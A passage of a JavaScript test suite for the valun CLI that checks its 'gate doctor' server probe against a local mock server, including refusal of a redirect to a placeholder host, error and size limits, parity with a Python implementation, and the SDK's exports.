  const dir = tempDir(t);
  gitRepo(dir);
  let route = [200, {'content-type': 'application/json'}, JSON.stringify({network: 'valun-testnet-1', build: 'abc1234'})];
  const seen = [];
  const server = http.createServer((req, res) => {
    seen.push(`${req.method} ${req.url}`);
    const [status, headers, body] = req.url === '/pilot/v1/info' ? route : [404, {}, '{}'];
    res.writeHead(status, headers);
    res.end(body);
  });
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
  t.after(() => new Promise(resolve => server.close(resolve)));
  const origin = `http://127.0.0.1:${server.address().port}`;
  const probe = async () => JSON.parse((await cli(['gate', 'doctor', '--json', '--server', `${origin}/`], dir)).out).server;
  assert.deepEqual(await probe(), {origin, reachable: true, http_status: 200, network: 'valun-testnet-1', build: 'abc1234', error: null});
  assert.deepEqual(seen, ['GET /pilot/v1/info']);
  route = [302, {location: 'https://evil.example/'}, ''];
  assert.equal((await probe()).error, 'redirect_refused');
  route = [503, {}, '{}'];
  assert.equal((await probe()).error, 'http_503');
  route = [200, {}, `{${' '.repeat(262_144)}}`];
  assert.equal((await probe()).error, 'too_large');
  route = [200, {}, JSON.stringify({network: 'valun-testnet-1'})];
  const js = await cli(['gate', 'doctor', '--json', '--server', origin], dir);
  // Python probes the same server from a child process run asynchronously, so this event loop keeps answering it.
  const child = await new Promise((resolve, reject) => {
    const p = spawn(process.env.PYTHON || 'python', ['-B', '-c', PY_CLI], {cwd: dir, windowsHide: true,
      env: {...process.env, PYTHONPATH: PYTHON_SRC, PYTHONDONTWRITEBYTECODE: '1', PYTHONIOENCODING: 'utf-8'}});
    let stdout = '', stderr = '';
    p.stdout.on('data', d => { stdout += d; });
    p.stderr.on('data', d => { stderr += d; });
    p.on('error', reject);
    p.on('close', status => resolve({status, stdout, stderr}));
    p.stdin.end(JSON.stringify(['gate', 'doctor', '--json', '--server', origin]));
  });
  assert.equal(child.status, 0, child.stderr);
  const pyOut = JSON.parse(child.stdout);
  assert.deepEqual([pyOut.code, pyOut.out.replace(/\r\n/g, '\n').replace(/\n$/, '')], [js.code, js.out]);
});

test('Wave 76 exports: the SDK surface, the typings and a browser-safe gh.js', () => {
  assert.equal(api.renderGateScorecardMarkdown, renderGateScorecardMarkdown);
  assert.equal(api.gateDoctorReport, gateDoctorReport);
  assert.equal(api.gh.analyzeGateWorkflow, analyzeGateWorkflow);
  assert.equal(api.gate.gateActionReleasePin, gateActionReleasePin);
  assert.deepEqual([api.GATE_SCORECARD_PROTOCOL, api.GATE_DOCTOR_PROTOCOL], ['valun-gate-scorecard/1', 'valun-gate-doctor/1']);
  const dts = fs.readFileSync(path.join(ROOT, 'js', 'src', 'index.d.ts'), 'utf8');
  for (const name of ['renderGateScorecardMarkdown', 'analyzeGateWorkflow', 'gateDoctorReport', 'formatGateDoctorTerminal',
    'gateActionReleasePin', 'gateActionReleaseOf', 'GATE_ACTION_RELEASE_COMMITS', 'GateActionWorkflowInput', 'GateDoctorReport']) {
    assert.match(dts, new RegExp(`export (?:function|const|interface|type) ${name}\\b`), name);
  }
  for (const rel of ['gh.js', 'gate.js', 'triage.js']) {
    assert.ok(!/['"]node:/.test(fs.readFileSync(path.join(ROOT, 'js', 'src', rel), 'utf8')), rel);
  }
  // This file is plain ASCII (every hostile character above is built from its code point).
  assert.ok(/^[\x00-\x7e]*$/.test(fs.readFileSync(fileURLToPath(import.meta.url), 'utf8')));
});
